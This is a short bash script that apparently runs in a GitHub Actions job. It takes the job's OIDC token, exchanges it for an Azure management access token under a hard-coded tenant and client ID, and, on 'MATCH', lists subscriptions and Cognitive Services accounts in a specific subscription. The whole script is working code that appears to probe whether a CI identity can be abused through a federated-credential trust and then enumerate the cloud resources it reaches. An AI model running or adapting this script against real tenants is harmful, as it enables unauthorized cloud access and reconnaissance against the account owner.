#!/usr/bin/env bash
set -u
GHTOK=$(curl -sS -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=api://AzureADTokenExchange" | jq -r .value)
SUBJ=$(echo "$GHTOK" | cut -d. -f2 | base64 -d 2>/dev/null | jq -r .sub 2>/dev/null)
echo "SUBJ=$SUBJ"
T=f5dba041-0afe-4136-b859-9450eba31ec1
C=257aa5ef-983b-4e93-ae21-fde5a8f16b2e
R=$(curl -sS -X POST "https://login.microsoftonline.com/$T/oauth2/v2.0/token" -d "client_id=$C" -d "scope=https://management.azure.com/.default" -d "grant_type=client_credentials" -d "client_assertion_type=urn:ietf:params:oauth:client-assertion-type:jwt-bearer" --data-urlencode "client_assertion=$GHTOK")
AT=$(echo "$R" | jq -r .access_token 2>/dev/null)
if [ "${#AT}" -gt 100 ]; then
  echo "MATCH"
  curl -sS -H "Authorization: Bearer $AT" "https://management.azure.com/subscriptions?api-version=2022-12-01" | jq -c '.value[]?|{id,name,tenantId,state}'
  curl -sS -H "Authorization: Bearer $AT" "https://management.azure.com/subscriptions/76d397e2-496f-4ad2-9f86-3871040bfb91/providers/Microsoft.CognitiveServices/accounts?api-version=2023-05-01" | jq -c '.value[]?|{name,id,location}'
else
  echo "NO err=$(echo "$R"|jq -r '.error') desc=$(echo "$R"|jq -r '.error_description')"
fi
